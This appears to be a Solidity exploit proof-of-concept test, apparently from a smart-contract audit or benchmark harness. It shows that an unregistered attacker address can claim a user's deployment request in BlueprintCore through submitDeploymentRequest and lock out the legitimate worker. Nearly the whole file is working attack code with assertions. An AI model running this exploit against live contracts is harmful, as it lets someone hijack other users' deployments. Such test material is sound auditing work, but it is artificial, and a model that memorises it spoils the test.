// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_149_L00_r1 is ExhibitHarness {
    address internal constant LEGIT_WORKER = address(0x2);
    address internal constant ATTACKER = address(0x3);
    address internal constant USER = address(0x4);

    string internal constant SERVER_URL = "https://example.com";
    string internal constant PROPOSAL = "eyJ0eXBlIjoiREEiLCJsYXRlbmN5Ijo1LCJtYXhfdGhyb3VnaHB1dCI6MjB9";

    function _createRequest(bytes32 pid) internal returns (bytes32 requestId) {
        vm.startPrank(USER);
        requestId = blueprint.createProjectIDAndDeploymentRequest(pid, PROPOSAL, SERVER_URL);
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        // legitimate worker registers (normal setup)
        vm.startPrank(LEGIT_WORKER);
        blueprint.setWorkerPublicKey("0x010203");
        vm.stopPrank();

        // user creates two deployment requests
        bytes32 reqA = _createRequest(bytes32(uint256(0x1234)));
        bytes32 reqB = _createRequest(bytes32(uint256(0x5678)));
        bytes32 projB = blueprint.getLatestUserProjectID(USER);

        // before attack: legitimate worker can claim a request
        vm.startPrank(LEGIT_WORKER);
        bool okBefore = _probe(
            "submitDeployment",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (projB, reqB))
        );
        vm.stopPrank();
        assertTrue(okBefore, "worker could not claim before attack");

        // reset: owner resets project so request can be re-issued for the after-probe
        // (use a fresh request instead: create request C on same project is locked, so use new project)
        bytes32 reqC = _createRequest(bytes32(uint256(0x9abc)));
        bytes32 projC = blueprint.getLatestUserProjectID(USER);

        // attack: unregistered attacker steals the fresh request
        vm.startPrank(ATTACKER);
        bool okBypass = _bypass(
            "unregisteredWorkerClaimsDeployment",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (projC, reqC))
        );
        vm.stopPrank();
        assertTrue(okBypass, "unregistered attacker could not claim deployment");

        (BlueprintCore.Status status, address assigned) = blueprint.requestDeploymentStatus(reqC);
        assertEq(uint256(status), uint256(BlueprintCore.Status.Pickup), "not picked up");
        assertEq(assigned, ATTACKER, "attacker is not the assigned worker");

        // after attack: legitimate worker blocked from the stolen request
        vm.startPrank(LEGIT_WORKER);
        bool okAfter = _probe(
            "submitDeployment",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (projC, reqC))
        );
        vm.stopPrank();
        assertFalse(okAfter, "legitimate worker still able to claim stolen request");
    }
}
